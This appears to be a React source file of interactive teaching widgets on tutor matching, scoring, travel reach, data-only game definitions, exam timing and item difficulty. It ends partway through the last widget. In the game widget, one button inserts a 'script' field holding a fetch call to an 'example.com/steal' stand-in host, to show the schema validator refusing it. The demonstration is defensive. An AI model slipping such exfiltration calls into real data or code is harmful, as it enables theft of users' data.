// Interactive parts of the grey group (chapters 11 to 13): matching, learning apps and ads.
// The file exports one object: name of the part -> React component. All numbers are invented examples.
import { useMemo, useState } from 'react';
import { Bench, Slider, Choice, Check, Plot, Bars, Legend, path, rng, gauss, fmt, rp, pct, clamp, useWidth } from '../lib.jsx';

/* ------------------------------------------------------------------ stable */

const STUDENTS = ['Dimas', 'Ayu', 'Bayu', 'Citra'];
const TUTORS = ['Rina', 'Sigit', 'Tari', 'Umar'];
// Ranked lists (first = best). Invented, so that the proposing side changes the result.
const PREF_S = { Dimas: ['Rina', 'Tari', 'Umar', 'Sigit'], Ayu: ['Umar', 'Rina', 'Tari', 'Sigit'], Bayu: ['Rina', 'Sigit', 'Tari', 'Umar'], Citra: ['Umar', 'Sigit', 'Tari', 'Rina'] };
const PREF_T = { Rina: ['Citra', 'Ayu', 'Dimas', 'Bayu'], Sigit: ['Ayu', 'Dimas', 'Citra', 'Bayu'], Tari: ['Dimas', 'Ayu', 'Bayu', 'Citra'], Umar: ['Bayu', 'Dimas', 'Ayu', 'Citra'] };

/** Deferred acceptance. Returns one event for each proposal, and the holds after it. */
function deferred(proposers, pp, rp2) {
  const next = Object.fromEntries(proposers.map((p) => [p, 0]));
  const held = {}; // receiver -> proposer
  const free = [...proposers];
  const steps = [];
  while (free.length) {
    const p = free.shift();
    const r = pp[p][next[p]++];
    const cur = held[r];
    let text;
    if (!cur) { held[r] = p; text = `${p} asks ${r}. ${r} has no offer yet, so ${r} holds ${p}.`; steps.push({ p, r, ok: true, out: null }); }
    else if (rp2[r].indexOf(p) < rp2[r].indexOf(cur)) { held[r] = p; free.push(cur); text = `${p} asks ${r}. ${r} likes ${p} more than ${cur}, so ${r} holds ${p} and lets ${cur} go.`; steps.push({ p, r, ok: true, out: cur }); }
    else { free.push(p); text = `${p} asks ${r}. ${r} keeps ${cur}, whom ${r} likes more, and says no to ${p}.`; steps.push({ p, r, ok: false, out: null }); }
    steps[steps.length - 1].text = text;
    steps[steps.length - 1].held = { ...held };
  }
  return steps;
}
/** First come, first served: each student in turn takes the best tutor who is still free. */
function firstCome() {
  const taken = {}; const steps = [];
  for (const s of STUDENTS) {
    const t = PREF_S[s].find((x) => !Object.values(taken).includes(x));
    taken[s] = t;
    const held = Object.fromEntries(Object.entries(taken).map(([a, b]) => [b, a]));
    steps.push({ p: s, r: t, ok: true, out: null, held, text: `${s} is next in the queue and takes ${t}, the best tutor who is still free.` });
  }
  return steps;
}
/** Pairs (student, tutor) who both prefer each other to the partners that they have. */
function blocking(pairs) {
  const tOf = {}; const sOf = {};
  for (const [t, s] of Object.entries(pairs)) { tOf[s] = t; sOf[t] = s; }
  const out = [];
  for (const s of STUDENTS) for (const t of TUTORS) {
    if (tOf[s] === t) continue;
    const sWants = PREF_S[s].indexOf(t) < PREF_S[s].indexOf(tOf[s]);
    const tWants = PREF_T[t].indexOf(s) < PREF_T[t].indexOf(sOf[t]);
    if (sWants && tWants) out.push([s, t]);
  }
  return out;
}

function Stable() {
  const [method, setMethod] = useState('students');
  const steps = useMemo(() => (method === 'students' ? deferred(STUDENTS, PREF_S, PREF_T).map((e) => ({ ...e, sView: true }))
    : method === 'tutors' ? deferred(TUTORS, PREF_T, PREF_S).map((e) => {
      // Turn the view around: held is student -> tutor here, the picture wants tutor -> student.
      const held = Object.fromEntries(Object.entries(e.held).map(([s, t]) => [t, s]));
      return { ...e, held, sView: false };
    }) : firstCome().map((e) => ({ ...e, sView: true }))), [method]);
  const [step, setStep] = useState(3);
  const n = steps.length;
  const k = clamp(step, 0, n);
  const ev = k > 0 ? steps[k - 1] : null;
  const held = ev ? ev.held : {};
  const done = k === n;
  const block = done ? blocking(held) : [];
  const [ref, W] = useWidth(560);
  const H = 250, top = 34, gap = (H - top - 20) / 3;
  const xs = 92, xt = W - 92;
  const yS = (s) => top + STUDENTS.indexOf(s) * gap, yT = (t) => top + TUTORS.indexOf(t) * gap;
  const setM = (m) => { setMethod(m); setStep(0); };
  const final = Object.entries(held).map(([t, s]) => `${s} with ${t}`).join(', ');
  const happy = (s) => { const t = Object.entries(held).find(([, x]) => x === s)?.[0]; return t ? PREF_S[s].indexOf(t) + 1 : null; };
  const avg = done ? STUDENTS.reduce((a, s) => a + happy(s), 0) / 4 : 0;
  const who = method === 'students' ? 'The students ask.' : method === 'tutors' ? 'The tutors ask.' : 'Students take tutors in queue order.';
  const out = !ev ? `Step 0 of ${n}. ${who} Nobody has moved yet. Move the step slider or press "Next step".`
    : done ? `Final: ${final}. ${block.length ? `Not stable: ${block.map(([s, t]) => `${s} and ${t}`).join('; ')} prefer each other to their partners, so they would leave the platform and agree privately.` : 'Stable: no student and tutor prefer each other to the partners that they got.'} On average a student got choice number ${fmt(avg, 2)} of 4.`
      : `Step ${k} of ${n}. ${ev.text}`;
  return (
    <Bench id="stable" title="Who teaches whom? Step through a stable matching"
      lead="Four students and four tutors rank each other. The lists are invented. Choose who asks first, then go step by step. Lines show the offers that are held at this moment."
      controls={<>
        <Choice label="Method" value={method} onChange={setM} id="stable-method" options={[['students', 'Students ask'], ['tutors', 'Tutors ask'], ['queue', 'First come, first served']]} />
        <Slider label="Step" value={k} min={0} max={n} onChange={setStep} id="stable-step" show={(v) => v + ' of ' + n} />
        <div className="stable-btns">
          <button type="button" onClick={() => setStep(Math.max(0, k - 1))} disabled={k === 0} data-testid="stable-back">Back</button>
          <button type="button" onClick={() => setStep(Math.min(n, k + 1))} disabled={done} data-testid="stable-next">Next step</button>
          <button type="button" onClick={() => setStep(n)} disabled={done} data-testid="stable-end">To the end</button>
        </div>
        <table className="stable-prefs">
          <caption>Ranked lists, best first</caption>
          <tbody>
            {STUDENTS.map((s) => <tr key={s}><th scope="row">{s}</th><td>{PREF_S[s].join(', ')}</td></tr>)}
            {TUTORS.map((t) => <tr key={t}><th scope="row">{t}</th><td>{PREF_T[t].join(', ')}</td></tr>)}
          </tbody>
        </table>
      </>}
      out={out}
      note="A simple model: deferred acceptance (Gale and Shapley). The side that asks moves down its list. The side that is asked holds the best offer so far and says no to the others. Real tutors can teach more than one student, and real lists change with price and time. Those cases need other versions of the method.">
      <div ref={ref} className="stable-pic">
        <svg width={W} height={H} role="img" aria-label={'Matching picture. ' + out}>
          <text x={xs} y={14} textAnchor="end" className="stable-head">Students</text>
          <text x={xt} y={14} className="stable-head">Tutors</text>
          {Object.entries(held).map(([t, s]) => <line key={t + s} x1={xs + 6} y1={yS(s)} x2={xt - 6} y2={yT(t)} className="stable-hold" />)}
          {ev && !done && <line x1={xs + 6} y1={yS(ev.sView ? ev.p : ev.r)} x2={xt - 6} y2={yT(ev.sView ? ev.r : ev.p)} className={ev.ok ? 'stable-ask' : 'stable-no'} />}
          {block.map(([s, t]) => <line key={'b' + s + t} x1={xs + 6} y1={yS(s)} x2={xt - 6} y2={yT(t)} className="stable-block" />)}
          {STUDENTS.map((s) => <g key={s}><circle cx={xs} cy={yS(s)} r="6" className="stable-s" /><text x={xs - 12} y={yS(s) + 5} textAnchor="end" className="stable-name">{s}</text></g>)}
          {TUTORS.map((t) => <g key={t}><circle cx={xt} cy={yT(t)} r="6" className="stable-t" /><text x={xt + 12} y={yT(t) + 5} className="stable-name">{t}</text></g>)}
        </svg>
        <Legend items={[['var(--c1)', 'offer held', 'ln'], ['var(--c2)', 'new offer', 'ln'], ['var(--red)', done ? 'pair that would break away' : 'offer refused', 'ln']]} />
      </div>
    </Bench>
  );
}

/* ------------------------------------------------------------------ score */

const LO = 50000, HI = 90000; // fixed fee scale of the example
const BASE = [{ n: 'Rina', ab: 80, fee: 75000 }, { n: 'Sigit', ab: 65, fee: 60000 }, { n: 'Tari', ab: 55, fee: 70000 }, { n: 'Umar', ab: 40, fee: 85000 }];
const NEW = { n: 'Wati', ab: 70, fee: 55000 };
const fixedScore = (t, w) => w * (t.ab / 100) + (1 - w) * ((HI - t.fee) / (HI - LO));
const rankScores = (list, w) => list.map((t) => { const o = list.filter((x) => x !== t); return w * (o.filter((x) => x.ab < t.ab).length / o.length) + (1 - w) * (o.filter((x) => x.fee > t.fee).length / o.length); });

function Score() {
  const [w100, setW] = useState(60);
  const [rinaFee, setRinaFee] = useState(75000);
  const [wati, setWati] = useState(false);
  const w = w100 / 100;
  const base = BASE.map((t) => (t.n === 'Rina' ? { ...t, fee: rinaFee } : t));
  const list = wati ? [...base, NEW] : base;
  const fx = list.map((t) => [t.n, fixedScore(t, w)]);
  const rk = rankScores(list, w).map((v, i) => [list[i].n, v]);
  const sort = (a) => [...a].sort((x, y) => y[1] - x[1]);
  const fxS = sort(fx), rkS = sort(rk);
  const rk4 = rankScores(base, w).map((v, i) => [base[i].n, v]);
  const order = (a, x, y) => (a.find((r) => r[0] === x)[1] >= a.find((r) => r[0] === y)[1] ? x + ' before ' + y : y + ' before ' + x);
  const flip = wati && order(rk4, 'Rina', 'Sigit') !== order(rk, 'Rina', 'Sigit');
  const worth = w > 0 ? ((1 - w) / w) * 100 : Infinity;
  const col = (n) => (n === 'Rina' ? 'var(--c1)' : n === 'Wati' ? 'var(--c3)' : 'var(--c2)');
  const out = `Fixed scale: ${fxS[0][0]} comes first (${fmt(fxS[0][1], 3)}). Rank among candidates: ${rkS[0][0]} comes first. ${wati ? (flip ? `Wati joined, and the rank method now puts ${order(rk, 'Rina', 'Sigit')}. Their fees and abilities did not change.` : 'Wati joined. Here the order of Rina and Sigit stays the same in both methods.') : 'Tick "Wati joins" and watch the rank list.'} With ${w100} % weight on ability, the whole fee range is worth ${Number.isFinite(worth) ? fmt(worth, 1) : 'endless'} ability points.`;
  return (
    <Bench id="score" title="Which tutor comes first? Price and ability in one score"
      lead="Four tutors offer to teach mathematics to Dimas. Each has an ability index (0 to 100) and asks a fee per hour. All numbers are examples. The fee scale runs from Rp 50.000 (best) to Rp 90.000 (worst)."
      controls={<>
        <Slider label="Weight of ability" value={w100} min={0} max={100} step={5} onChange={setW} id="score-weight" show={(v) => `${v} % ability, ${100 - v} % fee`} />
        <Slider label="Fee that Rina asks" value={rinaFee} min={50000} max={90000} step={2500} onChange={setRinaFee} id="score-rina-fee" show={rp} />
        <Check label="Wati joins (ability 70, fee Rp 55.000)" value={wati} onChange={setWati} id="score-wati" />
        <table className="score-table">
          <thead><tr><th>Tutor</th><th>Ability</th><th>Fee</th></tr></thead>
          <tbody>{list.map((t) => <tr key={t.n}><td>{t.n}</td><td>{t.ab}</td><td>{rp(t.fee)}</td></tr>)}</tbody>
        </table>
      </>}
      out={out}
      note="A simple model: score = w × ability / 100 + (1 − w) × fee value, where fee value = (90.000 − fee) / (90.000 − 50.000). The rank method puts each tutor on the share of other candidates that are worse. A fixed scale keeps a score that depends only on the tutor. The weights here are examples, not advice.">
      <div className="score-cols">
        <div><h5>Fixed scale</h5><Bars label="Scores on a fixed scale" rows={fxS.map(([n, v]) => [n, v, col(n)])} max={1} f={(v) => v.toFixed(3)} /></div>
        <div><h5>Rank among candidates</h5><Bars label="Scores as a rank among candidates" rows={rkS.map(([n, v]) => [n, v, col(n)])} max={1} f={(v) => v.toFixed(3)} /></div>
      </div>
    </Bench>
  );
}

/* ------------------------------------------------------------------ reach */

const GX = 48, GY = 28, CELL = 0.4; // one cell = 400 m, the town is 19.2 km by 11.2 km
const SPEED = { walk: 4.5, bicycle: 12, motorbike: 20, car: 16 }; // average km/h on a main road with stops, examples
const MODE_NAME = { walk: 'on foot', bicycle: 'by bicycle', motorbike: 'by motorbike', car: 'by car' };
const RIVER = (x) => x === 28 || x === 29;
const isMain = (x, y) => x % 6 === 2 || y % 6 === 3;
const HOME = { x: 17, y: 14 };

function Reach() {
  const [mode, setMode] = useState('motorbike');
  const [min, setMin] = useState(30);
  const [closed, setClosed] = useState(false);
  const bridges = closed ? [3] : [3, 21];
  const tutors = useMemo(() => { const r = rng(17); const t = []; while (t.length < 40) { const x = Math.floor(r() * GX), y = Math.floor(r() * GY); if (!RIVER(x) && !(x === HOME.x && y === HOME.y)) t.push({ i: t.length, x, y }); } return t; }, []);
  // Minutes to each cell: Dijkstra on the grid. Side streets are slower than main roads for vehicles.
  const dist = useMemo(() => {
    const v = SPEED[mode];
    const cost = (x, y) => { if (RIVER(x) && !bridges.includes(y)) return Infinity; const s = mode === 'walk' || isMain(x, y) ? v : v * 0.55; return (CELL / s) * 60; };
    const d = Array.from({ length: GY }, () => Array(GX).fill(Infinity));
    const done = Array.from({ length: GY }, () => Array(GX).fill(false));
    d[HOME.y][HOME.x] = 0;
    for (;;) {
      let bx = -1, by = -1, bv = Infinity;
      for (let y = 0; y < GY; y++) for (let x = 0; x < GX; x++) if (!done[y][x] && d[y][x] < bv) { bv = d[y][x]; bx = x; by = y; }
      if (bx < 0) break;
      done[by][bx] = true;
      for (const [dx, dy] of [[1, 0], [-1, 0], [0, 1], [0, -1]]) {
        const nx = bx + dx, ny = by + dy;
        if (nx < 0 || ny < 0 || nx >= GX || ny >= GY) continue;
        const c = (cost(bx, by) + cost(nx, ny)) / 2;
        if (bv + c < d[ny][nx]) d[ny][nx] = bv + c;
      }
    }
    return d;
  }, [mode, closed]);
  const km = (SPEED[mode] * min) / 60, rCells = km / CELL;
  const inCircle = (t) => Math.hypot(t.x - HOME.x, t.y - HOME.y) <= rCells;
  const onRoad = (t) => dist[t.y][t.x] <= min;
  const nC = tutors.filter(inCircle).length, nR = tutors.filter(onRoad).length;
  const fooled = tutors.filter((t) => inCircle(t) && !onRoad(t)).length;
  const missed = tutors.filter((t) => !inCircle(t) && onRoad(t)).length;
  const S = 10, W = GX * S, H = GY * S;
  const out = `${MODE_NAME[mode][0].toUpperCase() + MODE_NAME[mode].slice(1)} in ${min} minutes: the circle has a radius of ${fmt(km, 1)} km and holds ${nC} tutors. The road area holds ${nR}. ${fooled ? `${fooled} tutor${fooled > 1 ? 's look' : ' looks'} near but cannot arrive in time.` : 'No tutor in the circle is too far on the roads.'}${missed ? ` ${missed} outside the circle can arrive in time.` : ''}${closed ? ' One bridge is closed.' : ''}`;
  return (
    <Bench id="reach" title="Who can arrive in 30 minutes? Roads against a circle"
      lead="An invented town of 19 km by 11 km. A river has two bridges. Main roads are the faster lines. The shaded area is what a routing engine gives: the places from which a tutor can reach Dimas in time. The dashed circle is the straight-line guess."
      controls={<>
        <Choice label="How the tutor travels" value={mode} onChange={setMode} id="reach-mode" options={Object.keys(SPEED).map((m) => [m, `${m === 'motorbike' ? 'Motorbike' : m[0].toUpperCase() + m.slice(1)} (${SPEED[m]} km/h)`])} />
        <Slider label="Time limit" value={min} min={10} max={45} step={5} onChange={setMin} id="reach-min" show={(v) => v + ' min'} />
        <Check label="Close the south bridge for repairs" value={closed} onChange={setClosed} id="reach-bridge" />
        <Legend items={[['var(--c1)', 'tutor inside the road area', 'dot'], ['var(--red)', 'inside the circle only', 'dot'], ['var(--muted)', 'outside', 'dot'], ['var(--ink)', "Dimas's home", 'sq']]} />
      </>}
      out={out}
      note="A simple model: a grid of 400 m cells, a fixed average speed on main roads, 55 % of it on side streets, and no traffic jams. The circle uses radius = speed × time. Real engines use the road map, one-way streets and turn costs, and the area from the tutor to the student can differ from the area in the other direction.">
      <svg viewBox={`0 0 ${W} ${H}`} className="reach-town" role="img" aria-label={'Town map. ' + out}>
        {dist.map((row, y) => row.map((m, x) => <rect key={x + '-' + y} x={x * S} y={y * S} width={S} height={S} className={RIVER(x) ? (bridges.includes(y) ? 'reach-bridge' : 'reach-river') : m <= min ? (isMain(x, y) ? 'reach-in-main' : 'reach-in') : isMain(x, y) ? 'reach-main' : 'reach-cell'} />))}
        <circle cx={(HOME.x + 0.5) * S} cy={(HOME.y + 0.5) * S} r={rCells * S} className="reach-circle" />
        {tutors.map((t) => <circle key={t.i} cx={(t.x + 0.5) * S} cy={(t.y + 0.5) * S} r="4.2" className={onRoad(t) ? 'reach-ok' : inCircle(t) ? 'reach-false' : 'reach-out'} />)}
        <rect x={HOME.x * S + 1} y={HOME.y * S + 1} width={S - 2} height={S - 2} className="reach-home" />
      </svg>
    </Bench>
  );
}

/* ------------------------------------------------------------------ game */

const LIBRARY = {
  question_maker: 'makes arithmetic questions from op, min, max and count',
  number_pad: 'the player types the answer with number buttons',
  choice_buttons: 'the player selects one of four answers',
  score: 'counts points for each right answer',
  lives: 'ends the game after a number of wrong answers',
};
const START = {
  id: 'add-to-20', title: 'Addition to 20', grades: [1, 2], subject: 'mathematics',
  components: [
    { type: 'question_maker', op: '+', min: 1, max: 10, count: 5 },
    { type: 'choice_buttons' },
    { type: 'score', points_per_right: 10 },
    { type: 'lives', count: 3 },
  ],
};
const ALLOWED_KEYS = { question_maker: ['type', 'op', 'min', 'max', 'count'], number_pad: ['type'], choice_buttons: ['type'], score: ['type', 'points_per_right'], lives: ['type', 'count'] };

function check(text) {
  let def;
  try { def = JSON.parse(text); } catch (e) { return { errors: ['This is not valid JSON. ' + e.message], unknown: [] }; }
  const errors = [], unknown = [];
  if (!def || typeof def !== 'object' || Array.isArray(def)) return { errors: ['The definition must be one JSON object.'], unknown };
  for (const k of Object.keys(def)) if (!['id', 'title', 'grades', 'subject', 'components'].includes(k)) errors.push(`The field "${k}" is not in the schema. A definition carries no extra fields, so it cannot carry a script or a link.`);
  for (const k of ['id', 'title', 'subject']) if (typeof def[k] !== 'string' || !def[k] || def[k].length > 60) errors.push(`The field "${k}" must be a short text.`);
  if (!Array.isArray(def.grades) || !def.grades.length || !def.grades.every((g) => Number.isInteger(g) && g >= 1 && g <= 12)) errors.push('The field "grades" must list school grades from 1 to 12.');
  if (!Array.isArray(def.components) || !def.components.length || def.components.length > 10) errors.push('The field "components" must be a list of 1 to 10 parts.');
  else {
    for (const c of def.components) {
      if (!c || typeof c.type !== 'string') { errors.push('Each part needs a "type".'); continue; }
      if (!LIBRARY[c.type]) { unknown.push(c.type); continue; }
      for (const k of Object.keys(c)) if (!ALLOWED_KEYS[c.type].includes(k)) errors.push(`The part "${c.type}" has no field "${k}".`);
    }
    const g = def.components.find((c) => c && c.type === 'question_maker');
    if (!g) errors.push('A game needs one "question_maker".');
    else {
      if (!['+', '-', 'x'].includes(g.op)) errors.push('question_maker.op must be "+", "-" or "x".');
      if (!(Number.isInteger(g.min) && Number.isInteger(g.max) && g.min >= 0 && g.max >= g.min && g.max <= 1000)) errors.push('question_maker needs whole numbers with 0 ≤ min ≤ max ≤ 1000.');
      if (!(Number.isInteger(g.count) && g.count >= 1 && g.count <= 20)) errors.push('question_maker.count must be from 1 to 20.');
    }
    if (!def.components.some((c) => c && (c.type === 'number_pad' || c.type === 'choice_buttons'))) errors.push('A game needs "number_pad" or "choice_buttons" for the answer.');
    const lv = def.components.find((c) => c && c.type === 'lives');
    if (lv && !(Number.isInteger(lv.count) && lv.count >= 1 && lv.count <= 9)) errors.push('lives.count must be from 1 to 9.');
    const sc = def.components.find((c) => c && c.type === 'score');
    if (sc && sc.points_per_right !== undefined && !(Number.isInteger(sc.points_per_right) && sc.points_per_right >= 1 && sc.points_per_right <= 100)) errors.push('score.points_per_right must be from 1 to 100.');
  }
  return { def, errors, unknown };
}

function questions(g, seed) {
  const r = rng(seed);
  const pick = () => g.min + Math.floor(r() * (g.max - g.min + 1));
  return Array.from({ length: g.count }, () => {
    let p = pick(), q = pick(); if (g.op === '-' && q > p) [p, q] = [q, p];
    const ans = g.op === '+' ? p + q : g.op === '-' ? p - q : p * q;
    const opts = new Set([ans]); let guard = 0;
    while (opts.size < 4 && guard++ < 50) opts.add(Math.max(0, ans + Math.floor(r() * 9) - 4));
    return { text: `${p} ${g.op === 'x' ? '×' : g.op === '-' ? '−' : '+'} ${q}`, ans, opts: [...opts].sort((m, n) => m - n) };
  });
}

function Player({ def, onEnd }) {
  const comp = (t) => def.components.find((c) => c.type === t);
  const [round, setRound] = useState(1);
  const qs = useMemo(() => questions(comp('question_maker'), round * 31 + 7), [def, round]);
  const [i, setI] = useState(0), [typed, setTyped] = useState(''), [pts, setPts] = useState(0), [wrong, setWrong] = useState(0), [last, setLast] = useState('');
  const lives = comp('lives')?.count, per = comp('score')?.points_per_right ?? 1;
  const over = i >= qs.length || (lives && wrong >= lives);
  const answer = (v) => {
    const ok = v === qs[i].ans;
    setLast(ok ? 'Right.' : `Not yet: ${qs[i].text} = ${qs[i].ans}.`);
    const np = ok ? pts + per : pts, nw = ok ? wrong : wrong + 1;
    setPts(np); setWrong(nw); setTyped(''); setI(i + 1);
    if (i + 1 >= qs.length || (lives && nw >= lives)) onEnd(`The game ended with ${np} points after ${i + 1} questions.`);
  };
  const again = () => { setRound(round + 1); setI(0); setPts(0); setWrong(0); setLast(''); setTyped(''); onEnd(''); };
  return (
    <div className="game-box" data-testid="game-player">
      <div className="game-head"><b>{def.title}</b><span>{comp('score') ? `Points ${pts}` : ''}{lives ? `  Lives ${'♥'.repeat(Math.max(0, lives - wrong))}` : ''}</span></div>
      {over ? (
        <div className="game-end">
          <p><b>Finished.</b> {comp('score') ? `${pts} points.` : ''} {last}</p>
          <p className="game-small">The app now sends one result to the server, with an id that it made once. If the network repeats the message, the server still stores one result.</p>
          <button type="button" onClick={again} data-testid="game-again">Play again</button>
        </div>
      ) : (<>
        <p className="game-q" data-testid="game-q">Question {i + 1} of {qs.length}: <b>{qs[i].text} = {comp('number_pad') ? typed || '?' : '?'}</b></p>
        {comp('number_pad') ? (
          <div className="game-pad">
            {[1, 2, 3, 4, 5, 6, 7, 8, 9, 0].map((d) => <button type="button" key={d} onClick={() => setTyped((typed + d).slice(0, 6))} data-testid={'game-pad-' + d}>{d}</button>)}
            <button type="button" onClick={() => setTyped('')} data-testid="game-pad-clear">Clear</button>
            <button type="button" className="game-ok" disabled={!typed} onClick={() => answer(Number(typed))} data-testid="game-pad-ok">OK</button>
          </div>
        ) : (
          <div className="game-pad game-four">{qs[i].opts.map((o) => <button type="button" key={o} onClick={() => answer(o)} data-testid={'game-opt-' + o}>{o}</button>)}</div>
        )}
        <p className="game-small" aria-live="polite">{last}</p>
      </>)}
    </div>
  );
}

function Game() {
  const [text, setText] = useState(JSON.stringify(START, null, 2));
  const [ended, setEnded] = useState('');
  const v = useMemo(() => check(text), [text]);
  const playable = !v.errors.length && !v.unknown.length;
  const g = playable ? v.def.components.find((c) => c.type === 'question_maker') : null;
  const set = (t) => { setText(t); setEnded(''); };
  const edit = (fn) => { try { const d = JSON.parse(text); fn(d); set(JSON.stringify(d, null, 2)); } catch { set(text); } };
  const out = v.errors.length ? `The server refuses this definition: ${v.errors[0]}${v.errors.length > 1 ? ` (${v.errors.length - 1} more problem${v.errors.length > 2 ? 's' : ''})` : ''}`
    : v.unknown.length ? `The server accepts the definition, but this app version does not know the part "${v.unknown[0]}". The app hides this game and keeps working. A newer app shows it.`
      : `The server accepts the definition. The app plays ${g.count} questions with "${g.op}" and numbers from ${g.min} to ${g.max}, with ${v.def.components.map((c) => c.type).join(', ')}. ${ended}`;
  return (
    <Bench id="game" title="Can a game be only data?"
      lead="The text on the left is the whole game. It names parts from a fixed library and gives them values. The app on the right knows the library and plays the game. Change the text, or press a button, and watch what the server and the app do."
      controls={<>
        <div className="game-btns">
          <button type="button" onClick={() => set(JSON.stringify(START, null, 2))} data-testid="game-reset">Start again</button>
          <button type="button" onClick={() => edit((d) => { const q = d.components.find((c) => c.type === 'question_maker'); if (q) { q.op = 'x'; q.max = 9; } })} data-testid="game-times">Make it multiplication</button>
          <button type="button" onClick={() => edit((d) => { d.components = d.components.map((c) => (c.type === 'choice_buttons' ? { type: 'number_pad' } : c.type === 'number_pad' ? { type: 'choice_buttons' } : c)); })} data-testid="game-input">Swap the answer buttons</button>
          <button type="button" onClick={() => edit((d) => { d.components.push({ type: 'timer_race', seconds: 30 }); })} data-testid="game-unknown">Add a part this app lacks</button>
          <button type="button" onClick={() => edit((d) => { d.script = 'fetch("https://example.com/steal")'; })} data-testid="game-script">Add a script</button>
        </div>
        <label className="game-label" htmlFor="game-def">Game definition (JSON)</label>
        <textarea id="game-def" className="game-def" spellCheck="false" value={text} onChange={(e) => set(e.target.value)} data-testid="game-def" rows={16} />
        <p className="game-small">Library: {Object.entries(LIBRARY).map(([k, d]) => `${k} (${d})`).join('; ')}.</p>
      </>}
      out={out}
      note="A simple model: the server checks each definition against a strict schema with no free fields, and the app plays only the parts that it knows. A real system also limits sizes, keeps versions and tests each part.">
      {v.errors.length > 0 && <div className="game-refused" data-testid="game-errors"><b>Refused by the server</b><ul>{v.errors.map((e) => <li key={e}>{e}</li>)}</ul></div>}
      {!v.errors.length && v.unknown.length > 0 && <div className="game-hidden" data-testid="game-hidden"><b>Hidden in this app version.</b> Unknown part: {v.unknown.join(', ')}.</div>}
      {playable && <Player key={text} def={v.def} onEnd={setEnded} />}
    </Bench>
  );
}

/* ------------------------------------------------------------------ examclock */

const PLAN = [{ name: 'Numbers', items: 10, minutes: 15 }, { name: 'Algebra', items: 10, minutes: 20 }, { name: 'Graphs', items: 8, minutes: 15 }];

function ExamClock() {
  const [t, setT] = useState(33);
  const [sec, setSec] = useState(1);
  const [skew, setSkew] = useState(-5);
  const [offline, setOffline] = useState(false);
  const [grace, setGrace] = useState(0.5);
  let acc = 0; const parts = PLAN.map((p) => { const b = { ...p, from: acc, to: acc + p.minutes }; acc += p.minutes; return b; });
  const total = acc;
  const arrive = t + (offline ? 4 : 0);
  const target = parts[sec];
  const phone = t + skew;
  const ok = arrive >= target.from && arrive <= target.to + grace;
  const openNow = parts.findIndex((p) => t >= p.from && t < p.to);
  const phoneLeft = target.to - phone;
  const [ref, W] = useWidth(560);
  const H = 120, L = 12, R = W - 12, x = (m) => L + (m / (total + 5)) * (R - L);
  const why = arrive < target.from ? `the section opens at minute ${target.from} (the grace of ${fmt(grace * 60)} seconds applies only after the end)` : arrive > target.to + grace ? `the section closed at minute ${target.to}, and the grace of ${fmt(grace * 60)} seconds is over` : `it arrived at server minute ${fmt(arrive, 1)}, inside minutes ${target.from} to ${target.to} plus ${fmt(grace * 60)} seconds of grace`;
  const out = `${ok ? 'The server accepts' : 'The server refuses'} the answer for ${target.name}, because ${why}. ${offline ? 'The phone was offline, so the answer arrived 4 minutes after the student pressed send. ' : ''}The phone clock shows minute ${fmt(phone, 1)} and says ${phoneLeft > 0 ? fmt(phoneLeft, 1) + ' minutes are left' : 'the time is over'}. The server ignores the phone clock.`;
  return (
    <Bench id="examclock" title="Whose clock counts in a timed practice exam?"
      lead="An example practice exam with three timed sections: 28 questions in 50 minutes. The server starts the clock when the student begins. The phone shows a countdown, but its clock can be wrong or changed by hand."
      controls={<>
        <Slider label="Server time when the student presses send" value={t} min={0} max={55} step={0.5} onChange={setT} id="exam-time" show={(v) => 'minute ' + fmt(v, 1)} />
        <Choice label="The answer is for" value={sec} onChange={setSec} id="exam-section" options={parts.map((p, i) => [i, p.name])} />
        <Slider label="Error of the phone clock" value={skew} min={-10} max={10} step={1} onChange={setSkew} id="exam-skew" show={(v) => (v > 0 ? '+' : v < 0 ? '−' : '') + Math.abs(v) + ' min'} />
        <Slider label="Grace for a slow network" value={grace} min={0} max={2} step={0.5} onChange={setGrace} id="exam-grace" show={(v) => fmt(v * 60) + ' s'} />
        <Check label="The phone is offline for 4 minutes" value={offline} onChange={setOffline} id="exam-offline" />
      </>}
      out={out}
      note="A simple model: accept an answer only if the server receives it between the start and the end of its section, plus a small grace. The client never gets the answer key before the end. A real system also saves each answer at once, so a lost connection loses little.">
      <div ref={ref} className="exam-pic">
        <svg width={W} height={H} role="img" aria-label={'Exam timeline. ' + out}>
          {parts.map((p, i) => <g key={p.name}>
            <rect x={x(p.from)} y={30} width={x(p.to) - x(p.from) - 2} height={34} rx="3" className={'exam-seg' + (i === sec ? ' exam-target' : '') + (i === openNow ? ' exam-open' : '')} />
            <text x={x(p.from) + 6} y={52} className="exam-label">{x(p.to) - x(p.from) > 110 ? `${p.name}, ${p.items} q` : p.name}</text>
            <text x={x(p.from)} y={80} className="exam-tick">{p.from}</text>
          </g>)}
          <text x={x(total)} y={80} className="exam-tick" textAnchor="middle">{total}</text>
          <line x1={x(t)} x2={x(t)} y1={22} y2={70} className="exam-server" />
          <text x={x(t)} y={16} textAnchor="middle" className="exam-mark">server</text>
          {offline && <><line x1={x(arrive)} x2={x(arrive)} y1={26} y2={70} className="exam-arrive" /><text x={x(arrive)} y={104} textAnchor="middle" className="exam-mark">arrives</text></>}
          <line x1={x(clamp(phone, 0, total + 5))} x2={x(clamp(phone, 0, total + 5))} y1={26} y2={70} className="exam-phone" />
          <text x={x(clamp(phone, 0, total + 5))} y={offline ? 118 : 96} textAnchor="middle" className="exam-mark">phone</text>
        </svg>
      </div>
    </Bench>
  );
}

/* ------------------------------------------------------------------ item */

const P2 = (th, a, b) => 1 / (1 + Math.exp(-a * (th - b)));
const word = (th) => (th < -1.5 ? 'weak' : th < -0.5 ? 'below the middle' : th <= 0.5 ? 'in the middle' : th <= 1.5 ? 'above the middle' : 'strong');

function Item() {
  const [th, setTh] = useState(1);
  const [bE, setBE] = useState(-1.5);
  const [bH, setBH] = useState(1.5);
  const [a, setA] = useState(1.5);
  const pE = P2(th, a, bE), pH = P2(th, a, bH);
  const iE = a * a * pE * (1 - pE), iH = a * a * pH * (1 - pH);
  const xs = Array.from({ length: 121 }, (_, i) => -3 + i * 0.05);
  const more = iH > iE ? 'hard' : 'easy';
  const out = `A student who is ${word(th)} (ability ${fmt(th, 1)}) answers the easy question right with ${pct(pE)} chance and the hard one with ${pct(pH)}. For this student the ${more} question tells more: information ${fmt(Math.max(iE, iH), 2)} against ${fmt(Math.min(iE, iH), 2)}. A question says most about students near its difficulty.`;
  return (
    <Bench id="item" title="What does one right answer say about a student?"
